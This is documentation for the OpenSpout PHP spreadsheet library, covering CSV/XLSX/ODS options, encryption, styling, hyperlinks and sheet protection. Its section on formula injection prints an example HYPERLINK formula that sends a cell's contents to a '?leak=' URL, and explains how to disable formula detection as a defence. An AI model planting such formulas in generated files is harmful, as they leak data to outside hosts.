# Documentation

## Configuration for CSV

It is possible to configure both the CSV reader and writer to adapt them to your requirements:

```php
use OpenSpout\Reader\CSV\Reader;
use OpenSpout\Reader\CSV\Options;

$reader = new Reader(new Options(
    FIELD_DELIMITER: '|',
    FIELD_ENCLOSURE: '@',
    FIELD_ESCAPE: '\\',
));
```

Additionally, if you need to read non UTF-8 files, you can specify the encoding of your file this way:

```php
use OpenSpout\Reader\CSV\Reader;
use OpenSpout\Reader\CSV\Options;

$reader = new Reader(new Options(
    ENCODING: 'UTF-16LE',
));
```

By default, the writer generates CSV files encoded in UTF-8, with a BOM.
It is however possible to not include the BOM:

```php
use OpenSpout\Writer\CSV\Writer;
use OpenSpout\Writer\CSV\Options;

$writer = new Writer(new Options(
    SHOULD_ADD_BOM: false,
));
```

The writer also supports customizing the line ending (EOL).
By default, the EOL is `"\n"` (LF). To produce [RFC 4180](https://www.rfc-editor.org/rfc/rfc4180) compliant CSV files, set the EOL to `"\r\n"` (CRLF):

```php
use OpenSpout\Writer\CSV\Writer;
use OpenSpout\Writer\CSV\Options;

$writer = new Writer(new Options(
    EOL: "\r\n",
));
```

## Configuration for XLSX and ODS

### New sheet creation

It is possible to change the behavior of the writers when the maximum number of rows (*1,048,576*) has been written in
the current sheet. By default, a new sheet is automatically created so that writing can keep going but that may not
always be preferable.

```php
use OpenSpout\Writer\ODS\Writer;
use OpenSpout\Writer\ODS\Options;

$writer = new Writer(new Options(
    SHOULD_CREATE_NEW_SHEETS_AUTOMATICALLY: false, // default:true, with false will stop writing new data when limit is reached
));
```

### Setting custom document creator (ODS writer)

It is possible to change default document creator.
The default creator is OpenSpout

```php
use OpenSpout\Writer\ODS\Options;
use OpenSpout\Writer\ODS\Writer;

$writer = new Writer();
$writer->setCreator('Custom creator');
```

### Setting custom document properties (XLSX writer)

It is possible to change default document properties.
The default values are as follows.

```php
use OpenSpout\Writer\XLSX\Options;
use OpenSpout\Writer\XLSX\Properties;
use OpenSpout\Writer\XLSX\Writer;

$writer = new Writer(new Options(
    properties: new Properties(
        title: 'Untitled Spreadsheet',
        subject: null,
        application: 'OpenSpout',
        creator: 'OpenSpout',
        lastModifiedBy: 'OpenSpout',
        keywords: null,
        description: null,
        category: null,
        language: null,
        customProperties: [
            'test' => 'Test'
        ]
    ),
));
```

### Sheet view (XLSX writer)

Sheet view settings must be configured before any rows are added to the sheet.

```php
use OpenSpout\Writer\XLSX\Entity\SheetView;
use OpenSpout\Writer\XLSX\Writer;

$sheetView = new SheetView(
    freezeRow: 2, // First row will be fixed
    freezeColumn: 'D', // Columns A to C will be fixed
    zoomScale: 150,
    showFormulas: true,
    showGridLines: false,
    showRowColHeaders: false,
    showZeros: false,
    rightToLeft: true,
    tabSelected: false,
    showOutlineSymbols: false,
    defaultGridColor: false,
    view: 'normal',
    topLeftCell: 'A2',
    colorId: 1,
    zoomScaleNormal: 70,
    zoomScalePageLayoutView: 80,
);
$writer = new Writer();
$writer->openToFile('output.xlsx');
$writer->getCurrentSheet()->setSheetView($sheetView);
$writer->close();
```

### Sheet view (ODS writer)

Since ODS view settings are associated with sheet names, the sheet name is required in `ViewSettings`.

```php
use OpenSpout\Writer\ODS\Entity\ViewSettings;
use OpenSpout\Writer\ODS\Writer;

$writer = new Writer();
$writer->openToFile('output.ods');
$sheet = $writer->getCurrentSheet();

$viewSettings = new ViewSettings(
    $sheet->getName(),
    freezeRow: 1,
    freezeColumn: 1,
    showGrid: false
);
$sheet->setSheetView($viewSettings);
$writer->close();
```

### AutoFilter (XLSX Writer)

AutoFilter can be configured using the `AutoFilter` class:

```
use OpenSpout\Writer\AutoFilter;
use OpenSpout\Writer\XLSX\Writer;

$autoFilter = new AutoFilter(0, 10, 5, 20);
$writer->getCurrentSheet()->setAutoFilter($autoFilter);
```

Note that columns are 0-indexed, while rows are 1-indexed.

### Using a custom temporary folder

Processing XLSX and ODS files requires temporary files to be created. By default, OpenSpout will use the system default
temporary folder (as returned by `sys_get_temp_dir()`). It is possible to override this by explicitly setting it on the
reader or writer:

```php
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;

$writer = new Writer(new Options(
    tempFolder: $customTempFolderPath,
));
```

### Strings storage (XLSX writer)

XLSX files support different ways to store the string values:

* Shared strings are meant to optimize file size by separating strings from the sheet representation and ignoring
  strings duplicates (if a string is used three times, only one string will be stored)
* Inline strings are less optimized (as duplicate strings are all stored) but is faster to process

In order to keep the memory usage really low, OpenSpout does not de-duplicate strings when using shared strings. It is
nevertheless possible to use this mode.

```php
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;

$writer = new Writer(new Options(
    SHOULD_USE_INLINE_STRINGS: false, // default:true, with false will use shared strings
));
```

> #### Note on Apple Numbers and iOS support
>
> Apple's products (Numbers and the iOS previewer) don't support inline strings and display empty cells instead.
> Therefore, if these platforms need to be supported, make sure to use shared strings!

### Compression level (XLSX and ODS writers)

XLSX and ODS files are zip archives. By default OpenSpout compresses its parts with libzip's default deflate level, which
produces the smallest files but is the slowest to write. For large spreadsheets, a lower level can make writing
noticeably faster in exchange for a slightly larger file:

```php
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;

$writer = new Writer(new Options(
    compressionLevel: 6, // 0 (no compression) to 9 (smallest file); default: null, libzip's default
));
```

The ODS writer accepts the same option. Its `mimetype` file is always stored uncompressed, as required by the ODF format.

### Date/Time formatting

When reading a spreadsheet containing dates or times, OpenSpout returns the values by default as `DateTime` objects.
It is possible to change this behavior and have a formatted date returned instead (e.g. "2016-11-29 1:22 AM"). The
format of the date corresponds to what is specified in the spreadsheet.

```php
use OpenSpout\Reader\XLSX\Reader;
use OpenSpout\Reader\XLSX\Options;

$reader = new Reader(new Options(
    SHOULD_FORMAT_DATES: true, // default:true, with false will return formatted dates
));
```

### Password-protected files (XLSX)

XLSX files that require a password to be opened can be both read and written, by giving the password in the options.
The `openssl` PHP extension is required.

```php
use OpenSpout\Reader\XLSX\Reader;
use OpenSpout\Reader\XLSX\Options;

$reader = new Reader(new Options(
    password: 'the password',
));
$reader->open('/path/to/protected.xlsx');
```

```php
use OpenSpout\Writer\XLSX\Encryption\Password;
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;

$password = Password::generate(); // or any password of 12 to 255 characters
$writer = new Writer(new Options(
    password: $password,
));
$writer->openToFile('/path/to/protected.xlsx'); // or openToBrowser()
```

The reader supports both encryption schemes defined for XLSX files: the "Agile" encryption, written by Excel 2010 and
later, and the "Standard" encryption, written by Excel 2007 and LibreOffice.

The writer has deliberately no crypto agility: it always uses the "Agile" encryption with AES-256 in CBC mode, SHA-512
hashing, 100,000 iterations of password hashing and 16 bytes salts, and the files it creates are compatible with both
Excel (2010 and later) and LibreOffice. Passwords must be 12 to 255 characters long: `Password::generate()` gives a
strong random one (32 random bytes, base64 encoded), that has to be kept, as it cannot be recovered.

> The 12 characters minimum does not make a password strong (`aaaaaaaaaaaa` is accepted), it is a minimum of awareness.
> It is also an exception to the idempotency of the library: a file protected with a shorter password can be read, but
> cannot be written back with the same password, and needs a new one.

Excel encrypts some files without asking for a password, with the default password `VelvetSweatshop`: there is no
fallback to it, so these files can only be read by explicitly giving `password: 'VelvetSweatshop'`.

> This is not the same as the workbook and sheet [protections](#protection), which only prevent users from changing a
> spreadsheet that anyone can open and read.

When a file cannot be decrypted, `open()` throws an `IOException` whose previous exception tells why:

```php
use OpenSpout\Common\Exception\IOException;
use OpenSpout\Reader\Exception\InvalidPasswordException;
use OpenSpout\Reader\Exception\PasswordRequiredException;

try {
    $reader->open('/path/to/protected.xlsx');
} catch (IOException $exception) {
    if ($exception->getPrevious() instanceof PasswordRequiredException) {
        // the file is protected, and no password was given
    } elseif ($exception->getPrevious() instanceof InvalidPasswordException) {
        // the given password is not the right one
    }
}
```

The other possible reasons are `UnsupportedEncryptionException` (e.g. files protected with a certificate) and
`EncryptedFileCorruptedException`.

> The content of a protected file is stored unencrypted in the [temporary folder](#using-a-custom-temporary-folder)
> (`tempFolder` option) while it is read or written, and is deleted when the reader or writer is closed: make sure to
> always call `close()`, and to use a temporary folder with appropriate permissions.

#### Adding or removing the password of an existing file

A password can be removed from a file by reading it with the password and writing its rows to a new file, but the
`FileDecryptor` and `FileEncryptor` helpers are a better fit, as they only wrap/unwrap the original file directly, 
without parsing it which is faster and byte-accurate.

To know whether a file is password-protected, and to remove its password:

```php
use OpenSpout\Reader\XLSX\Encryption\FileDecryptor;

$decryptor = new FileDecryptor();
if ($decryptor->isPasswordProtected('/path/to/file.xlsx')) {
    $decryptor->decrypt('/path/to/file.xlsx', 'the password', '/path/to/decrypted.xlsx');
}
```

To protect an existing XLSX file with a password:

```php
use OpenSpout\Writer\XLSX\Encryption\FileEncryptor;

(new FileEncryptor())->encrypt('/path/to/file.xlsx', 'a password of 12+ characters', '/path/to/protected.xlsx');
```

When writing, passwords must be 12 to 255 characters long, and protected files are limited to 2 GiB.
 
## Empty rows

By default, when OpenSpout reads a spreadsheet it skips empty rows and only return rows containing data.
This behavior can be changed so that OpenSpout returns all rows:

```php
use OpenSpout\Reader\CSV\Reader;
use OpenSpout\Reader\CSV\Options;

$reader = new Reader(new Options(
    SHOULD_PRESERVE_EMPTY_ROWS: true,
));
```
 
## Column widths

Column widths can be set on options for both ODS and XLSX writers:

```php
use OpenSpout\Common\Entity\Row;
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;

$options = new Options();
$writer = new Writer($options);
$writer->openToFile('/tmp/file.xlsx');
$writer->addRow(Row::fromValues(['foo', 'bar', 'baz']));

$options->setColumnWidth(10, 1);
$options->setColumnWidthForRange(12, 2, 3);
$writer->close();
```

Column widths can also be set at the sheet level for XLSX writers. Sheets that have column widths defined will not inherit any column widths from options.

```php
use OpenSpout\Common\Entity\Row;
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;

$writer = new Writer;
$writer->openToFile('/tmp/file.xlsx');
$writer->addRow(Row::fromValues(['foo', 'bar', 'baz']));

$sheet = $writer->getCurrentSheet();
$sheet->setColumnWidth(10, 1);
$sheet->setColumnWidthForRange(12, 2, 3);

$writer->close();
```

For XLSX readers, you can also retrieve the column widths:

```php
$reader = new \OpenSpout\Reader\XLSX\Reader();
$reader->open('input.xlsx');

foreach ($reader->getSheetIterator() as $sheet) {
  $colWidths = $sheet->getColumnWidths();
  foreach ($colWidths as $cw) {
    print "Columns $cw->start - $cw->end have width $cw->width\n";
  }
}
```

## Hidden, collapsed and outline-level columns

Columns can be hidden, marked as collapsed, or assigned an outline (grouping)
level. These attributes are set at the **sheet** level and work for both the XLSX
and ODS writers. Column indexes are 1-based, and each setter accepts either a list
of columns or a range.

```php
use OpenSpout\Common\Entity\Row;
use OpenSpout\Writer\XLSX\Writer;

$writer = new Writer();
$writer->openToFile('/tmp/file.xlsx');
$writer->addRow(Row::fromValues(['foo', 'bar', 'baz', 'qux']));

$sheet = $writer->getCurrentSheet();

// Hide a single column, several columns, or a range at once
$sheet->setColumnHidden(true, 1);
$sheet->setColumnHiddenForRange(true, 2, 3);

// Mark columns as collapsed
$sheet->setColumnCollapsed(true, 4);

// Assign an outline (grouping) level (0-7)
$sheet->setColumnOutlineLevel(1, 5);
$sheet->setColumnOutlineLevelForRange(1, 6, 7);

$writer->close();
```

Widths, hidden, collapsed and outline-level attributes are combined into minimal
`<col>` ranges for XLSX. For ODS, hidden and collapsed columns are written with
`table:visibility="collapse"`; note that ODS **outline-level grouping is not yet
supported** and is ignored for ODS output.

The declared values can also be read back from the sheet before closing:

```php
$sheet->getColumnHiddens();       // list of OpenSpout\Writer\Common\ColumnHidden
$sheet->getColumnCollapseds();    // list of OpenSpout\Writer\Common\ColumnCollapsed
$sheet->getColumnOutlineLevels(); // list of OpenSpout\Writer\Common\ColumnOutlineLevel
```

## Hidden, collapsed and outline-level rows

Rows can be hidden, marked as collapsed, or assigned an outline (grouping) level,
from 0 (not grouped) to 7. Unlike columns, rows are written as soon as they are
added, so these attributes are set on the **row** itself:

```php
use OpenSpout\Common\Entity\Row;
use OpenSpout\Writer\XLSX\Writer;

$writer = new Writer();
$writer->openToFile('/tmp/file.xlsx');

$writer->addRow(Row::fromValues(['Item A1', 30], outlineLevel: 1));
$writer->addRow(Row::fromValues(['Item A2', 30])->withOutlineLevel(1));
$writer->addRow(Row::fromValues(['Total A', 60]));

// A group collapsed when the file is opened: its rows are hidden, and the
// summary row (right below the group) is marked as collapsed
$writer->addRow(Row::fromValues(['Item B1', 20], outlineLevel: 1, hidden: true));
$writer->addRow(Row::fromValues(['Item B2', 20], outlineLevel: 1, hidden: true));
$writer->addRow(Row::fromValues(['Total B', 40], collapsed: true));

// A row can also be hidden on its own
$writer->addRow(Row::fromValues(['Internal note'])->withHidden(true));

$writer->close();
```

Empty rows are normally not written to XLSX files, but those having any of these
attributes are, so that they are not lost (and do not split the group they belong to).

Spreadsheet applications expect the summary row of a group right below it, and
draw the expand/collapse button next to that row. When the summary row comes
first, as for a heading followed by its details, tell the sheet so; the button
then sits next to the row above the group. The same goes for column groups,
whose summary column is expected to their right:

```php
$sheet = $writer->getCurrentSheet();
$sheet->setSummaryRowsBelowDetail(false);
$sheet->setSummaryColumnsRightOfDetail(false);

$writer->addRow(Row::fromValues(['Total A', 60]));
$writer->addRow(Row::fromValues(['Item A1', 30], outlineLevel: 1));
$writer->addRow(Row::fromValues(['Item A2', 30], outlineLevel: 1));
```

These settings apply to the whole sheet and can be changed until the writer is
closed. They are ignored for ODS output.

For ODS, hidden rows are written with `table:visibility="collapse"`. Note that ODS
**outline-level grouping is not yet supported**: outline levels are ignored for ODS
output, and so is the collapsed flag, as it only describes the state of a group.

The readers set these attributes too. For example, to skip the rows that are hidden,
whether by hand, by a filter or by a collapsed group:

```php
use OpenSpout\Reader\XLSX\Reader;

$reader = new Reader();
$reader->open('/tmp/file.xlsx');

foreach ($reader->getSheetIterator() as $sheet) {
    foreach ($sheet->getRowIterator() as $row) {
        if ($row->hidden) {
            continue;
        }

        // ...
    }
}

$reader->close();
```

The ODS reader only sets the hidden attribute. The XLSX reader does not read the
attributes of empty rows that have no end tag (`<row hidden="1"/>`).

## Cell merging

Cell can be merged with the XLSX writers:

```php
use OpenSpout\Common\Entity\Row;
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;

$options = new Options();
$writer = new Writer($options);
$writer->openToFile('/tmp/file.xlsx');
$writer->addRow(Row::fromValues(['foo', 'bar', 'baz']));

$options->mergeCells(0, 1, 0, 2, $writer->getCurrentSheet()->getIndex());
$writer->close();
```

## Page setup

```php
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;
use OpenSpout\Writer\XLSX\Options\PageMargin;
use OpenSpout\Writer\XLSX\Options\PageOrder;
use OpenSpout\Writer\XLSX\Options\PageOrientation;
use OpenSpout\Writer\XLSX\Options\PageSetup;
use OpenSpout\Writer\XLSX\Options\PaperSize;

$writer = new Writer(new Options(
    pageSetup: new PageSetup(
        PageOrientation::LANDSCAPE,
        PaperSize::A4,
        fitToHeight: 0,
        fitToWidth: 1,
        // order in which pages are printed when the sheet doesn't fit on one page:
        // DOWN_THEN_OVER (Excel's default) or OVER_THEN_DOWN
        pageOrder: PageOrder::OVER_THEN_DOWN,
    ),
    // set margin in inches: top, right, bottom, left, header, footer
    pageMargin: new PageMargin(0.75, 0.7, 0.75, 0.7, 0.3, 0.3),
));
```

## HeaderFooter

```php
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;
use OpenSpout\Writer\XLSX\Options\HeaderFooter;

$writer = new Writer(new Options(
    headerFooter: new HeaderFooter(
        'oddHeader',
        'oddFooter',
        'evenHeader',
        'evenFooter',
        true,  // differentOddEven, default value is false
    ),
));
```

The texts can contain the codes of Excel, such as `&L`, `&C` and `&R` for the left, center and right sections, `&P` for
the page number and `&N` for the number of pages. Write `&&` for an ampersand:

```php
new HeaderFooter(oddFooter: '&LR&&D report&RPage &P of &N');
```

## Styling

### Available styles

OpenSpout supports styling at cell level. It is possible to customize the fonts, backgrounds, alignment as
well as borders.

For fonts and alignments, OpenSpout does not support all the possible formatting options yet. But you can find the most
important ones:

| Category             | Property                | API
|:---------------------|:------------------------|:--------------------------------------
| Font                 | Bold                    | `Style::withFontBold()`
|                      | Italic                  | `Style::withFontItalic()`
|                      | Underline               | `Style::withFontUnderline()`
|                      | Strikethrough           | `Style::withFontStrikethrough()`
|                      | Font name               | `Style::withFontName('Arial')`
|                      | Font size               | `Style::withFontSize(14)`
|                      | Font color              | `Style::withFontColor(Color::BLUE)`
|                      |                         | `Style::withFontColor(Color::rgb(0, 128, 255))`
| Alignment            | Cell alignment          | `Style::withCellAlignment(CellAlignment::CENTER)`
|                      | Cell vertical alignment | `Style::withCellVerticalAlignment(CellVerticalAlignment::CENTER)`
|                      | Wrap text               | `Style::withShouldWrapText(true)`
| Format _(XLSX only)_ | Number format           | `Style::withFormat('0.000')`
|                      | Date format             | `Style::withFormat('m/d/yy h:mm')`


Adding borders to a row requires a ```Border``` object.

```php
use OpenSpout\Common\Entity\Cell;
use OpenSpout\Common\Entity\Row;
use OpenSpout\Common\Entity\Style\Style;
use OpenSpout\Common\Entity\Style\Border;
use OpenSpout\Common\Entity\Style\BorderName;
use OpenSpout\Common\Entity\Style\BorderPart;
use OpenSpout\Common\Entity\Style\BorderStyle;
use OpenSpout\Common\Entity\Style\BorderWidth;
use OpenSpout\Common\Entity\Style\Color;
use OpenSpout\Writer\XLSX\Writer;

$border = new Border(
    new BorderPart(BorderName::BOTTOM, Color::GREEN, BorderWidth::THIN, BorderStyle::DASHED)
);

$style = new Style(
    border: $border,
);
```

### Fallback style

OpenSpout will use a fallback style for all created rows. This style can be overridden this way:

```php
use OpenSpout\Common\Entity\Style\Style;
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options;

$fallbackStyle = new Style(
    fontName: 'Arial',
    fontSize: 11,
);

$writer = new Writer(new Options(FALLBACK_STYLE: $fallbackStyle));
$writer->openToFile($filePath);
```

## Cell comments
The XLSX writer has support for adding comments (notes) to cells. To create a 400x200 panel, with in **bold** the message
'WARNING' and 2 newlines, then in *italic* a warning message.

```php
use OpenSpout\Common\Entity\Cell;
use OpenSpout\Common\Entity\Row;
use OpenSpout\Common\Entity\Comment\Comment;
use OpenSpout\Common\Entity\Comment\TextRun;

$writer = new \OpenSpout\Writer\XLSX\Writer();
$writer->openToFile('output.xlsx');

$comment = new Comment(
    height: '200px',
    width: '400px',
    textRuns: [
        new TextRun(
            text: "WARNING\n\n",
            bold: true,
        ),
        new TextRun(
            text: 'There is something wrong with this cell',
            italic: true,
        ),
    ],
);

$cell = Cell::fromValue('Test', null, $comment);
$row = new Row([$cell]);
$writer->addRow($row);
$writer->close();
```

A comment renders as a panel that has a height and width, of which the following can be set:

- `height`: height of the panel, in CSS format (can be with 'px' or 'pt')
- `width`: width of the panel, in CSS format (can be with 'px' or 'pt')
- `marginLeft`: left margin of the panel, in CSS format (can be with 'px' or 'pt')
- `marginTop`: top margin of the panel, in CSS format (can be with 'px' or 'pt')
- `visible`: defines whether the panel is open or hidden, the default is **false**.
- `fillColor`: sets the background of the panel, defaults to **#FFFFE1** (light yellow)

Within the panel, you can have multiple lines that have their own styling.
Each is called a `TextRun` and after instantiation is must be added to the comment with `\OpenSpout\Common\Entity\Comment\Comment::addTextRun` API.

A TextRun can be styled using the following methods:

- `bold`: Defaults to **false**
- `italic`: Defaults to **false**
- `fontName`: Name of the font, defaults to **Tahoma**
- `fontColor`: Color of the font, defaults to **000000** (note it is a 8 character
- `fontSize`: Size of the font in points

## Cell hyperlinks

The XLSX writer has support for adding hyperlinks to cells. Hyperlinks can be added to `StringCell` (or when using 
`Cell::fromValue` with a string value).

```php
use OpenSpout\Common\Entity\Cell;
use OpenSpout\Common\Entity\Row;

$writer = new \OpenSpout\Writer\XLSX\Writer();
$writer->openToFile('output.xlsx');

// Using Cell::fromValue
$cell = Cell::fromValue('Click me', null, null, 'https://example.com');

// Or using StringCell directly
// $cell = new \OpenSpout\Common\Entity\Cell\StringCell('Click me', null, null, 'https://example.com');

$row = new Row([$cell]);
$writer->addRow($row);
$writer->close();
```

Add or remove hyperlinks from an existing `StringCell` using the `withHyperlink` and `withoutHyperlink` methods:

```php
$cellWithHyperlink = $cell->withHyperlink('https://example.com');
$cellWithoutHyperlink = $cellWithHyperlink->withoutHyperlink();
```

### Links within the workbook

Use `Hyperlink` to link to another cell or sheet of the same workbook. It takes care of quoting the sheet name:

```php
use OpenSpout\Common\Entity\Cell;
use OpenSpout\Common\Entity\Hyperlink;

// a cell on the same sheet
$cell = Cell::fromValue('Jump to totals', null, null, Hyperlink::toCell('A100'));

// a cell on another sheet
$cell = Cell::fromValue('Order 4711', null, null, Hyperlink::toCell('A42', 'Order Details'));

// a range on another sheet (the range gets selected)
$cell = Cell::fromValue('All orders', null, null, Hyperlink::toCell('B2:D10', 'Order Details'));

// another sheet (links to its cell A1)
$cell = Cell::fromValue('Show details', null, null, Hyperlink::toSheet('Order Details'));
```

External URLs can be passed either as a plain string, as shown above, or with `Hyperlink::toUrl()`. Both produce the
same result:

```php
$cell = Cell::fromValue('Click me', null, null, 'https://example.com');
$cell = Cell::fromValue('Click me', null, null, Hyperlink::toUrl('https://example.com'));
```

`Hyperlink` can be used everywhere a hyperlink string is accepted, including the `StringCell` constructor and
`withHyperlink()`:

```php
$cellWithHyperlink = $cell->withHyperlink(Hyperlink::toCell('A42', 'Order Details'));
```

### Hyperlink tooltips

Any `Hyperlink` can have a tooltip, which is shown when hovering the link:

```php
$cell = Cell::fromValue('Order 4711', null, null, Hyperlink::toCell('A42', 'Order Details')->withTooltip('Show order details'));
$cell = Cell::fromValue('Click me', null, null, Hyperlink::toUrl('https://example.com')->withTooltip('Opens example.com'));
```

## Formulas and untrusted data

`Cell::fromValue()`, and therefore `Row::fromValues()`, `Row::fromValuesWithStyle()` and `Row::fromValuesWithStyles()`,
turn every string starting with `=` into a `FormulaCell`. This is convenient when you write your own formulas, but it
is dangerous with data you don't control (user input, database content, imported files): a value such as
`=HYPERLINK("https://example.com/?leak="&A1, "Click me")` would be written as a real formula, and evaluated by the
spreadsheet application that opens the file. This is known as formula injection
([CWE-1236](https://cwe.mitre.org/data/definitions/1236.html)).

Pass `detectFormulas: false` to keep such strings as plain text: they become a `StringCell` instead of a `FormulaCell`.
Other value types (numbers, booleans, dates...) are not affected.

```php
use OpenSpout\Common\Entity\Cell;
use OpenSpout\Common\Entity\Row;

Cell::fromValue('=SUM(A1:A2)');                         // FormulaCell
Cell::fromValue('=SUM(A1:A2)', detectFormulas: false);  // StringCell, shown as "=SUM(A1:A2)"

$row = Row::fromValues($untrustedValues, detectFormulas: false);
$row = Row::fromValuesWithStyle($untrustedValues, $style, detectFormulas: false);
$row = Row::fromValuesWithStyles($untrustedValues, $columnStyles, detectFormulas: false);
```

> #### Note on CSV files
>
> This protects XLSX and ODS files only, where a `StringCell` is always stored as text.
> A CSV file has no cell types: the CSV writer writes a `StringCell` and a `FormulaCell` the same way, and
> spreadsheet applications may evaluate any value starting with `=`, `+`, `-`, `@`, a tab or a carriage return when
> opening it. If you write untrusted data to CSV, you need to neutralize those values yourself, for example by
> prefixing them with a single quote (`'`), as recommended by [OWASP](https://owasp.org/www-community/attacks/CSV_Injection).

## Playing with sheets

When creating a XLSX or ODS file, it is possible to control which sheet the data will be written into. At any time, you
can retrieve or set the current sheet:

```php
$firstSheet = $writer->getCurrentSheet();
$writer->addRow($rowForSheet1); // writes the row to the first sheet

$newSheet = $writer->addNewSheetAndMakeItCurrent();
$writer->addRow($rowForSheet2); // writes the row to the new sheet

$writer->setCurrentSheet($firstSheet);
$writer->addRow($anotherRowForSheet1); // append the row to the first sheet
```

It is also possible to retrieve all the sheets currently created:

```php
$sheets = $writer->getSheets();
```

It is possible to retrieve some sheet's attributes when reading:

```php
foreach ($reader->getSheetIterator() as $sheet) {
    $sheetName = $sheet->getName();
    $isSheetVisible = $sheet->isVisible();
    $isSheetActive = $sheet->isActive(); // active sheet when spreadsheet last saved
}
```

If you rely on the sheet's name in your application, you can customize it this way:

```php
// Accessing the sheet name when writing
$sheet = $writer->getCurrentSheet();
$sheetName = $sheet->getName();

// Customizing the sheet name when writing
$sheet = $writer->getCurrentSheet();
$sheet->setName('My custom name');
```

> Please note that Excel has some restrictions on the sheet's name:
> * it must not be blank
> * it must not exceed 31 characters
> * it must not contain these characters: \ / ? * : [ or ]
> * it must not start or end with a single quote
> * it must be unique (case-insensitively)
>
> Handling these restrictions is the developer's responsibility. OpenSpout does not try to automatically change the
> sheet's name, as one may rely on this name to be exactly what was passed in.

## Reader factory

In case of you have to manage multiple file format entries, you can use the reader factory for build your reader.  
The reader factory support two guessing method.

**Guess type by extension**

```php
$file = 'path/to/my_file.xlsx'

$reader = ReaderFactory::createFromFile($file); // return XLSX/Reader
$reader->open($file));

// Do stuff

$reader->close();
```

**Guess type by mime type**

```php
// "my_file" is an ods file.
$file = 'path/to/my_file.any'

$reader = ReaderFactory::createFromFileByMimeType($file); // return ODS/Reader
$reader->open($file));

// Do stuff

$reader->close();
```

## Protection

There are a number of ways to protect the editing of a spreadsheet.

> #### Note on security
>
> These protections are trivial to remove/bypass. They are only enforced if the application reading the spreadsheet
> chooses to respect them. They should not be relied upon.

### Workbook Protection

> #### Note on LibreOffice support
>
> LibreOffice does not respect workbook protection.

```php
use OpenSpout\Writer\XLSX\Writer;
use \OpenSpout\Writer\XLSX\Options
use OpenSpout\Writer\XLSX\Options\WorkbookProtection;

$protection = new WorkbookProtection(
    password: 'password',
    lockStructure: true, // Prevents adding, deleting, renaming, or rearranging worksheets
    lockRevisions: true, // Restricts revision history
    lockWindows: true, // Prevents resizing or moving the Excel window
);

$writer = new Writer(new Options(workbookProtection: $protection));
```


### Single Worksheet Protection

> #### Note on LibreOffice support
>
> LibreOffice only respects the following protections, all others will be ignored:
> - Select (un)protected cells
> - Insert rows/columns
> - Delete rows/columns

```php
use OpenSpout\Writer\XLSX\Writer;
use OpenSpout\Writer\XLSX\Options\SheetProtection;

$writer = new Writer();

$protection = new SheetProtection(
    password: 'password',
    lockSheet: true,
    lockColumnInsert: true,
    lockColumnDelete: true,
    lockColumnFormatting: true,
    lockRowInsert: true,
    lockRowDelete: true,
    lockRowFormatting: true,
    lockAutoFilter: true,
    lockSort: true,
    lockCellFormatting: true,
    lockLockedCellSelection: true,
    lockUnlockedCellsSelection: true,
    lockObjects: true,
    lockHyperlinkInsert: true,
    lockPivotTables: true,
    lockScenarios: true,
);

$writer
    ->getCurrentSheet()
    ->setSheetProtection($protection);
```
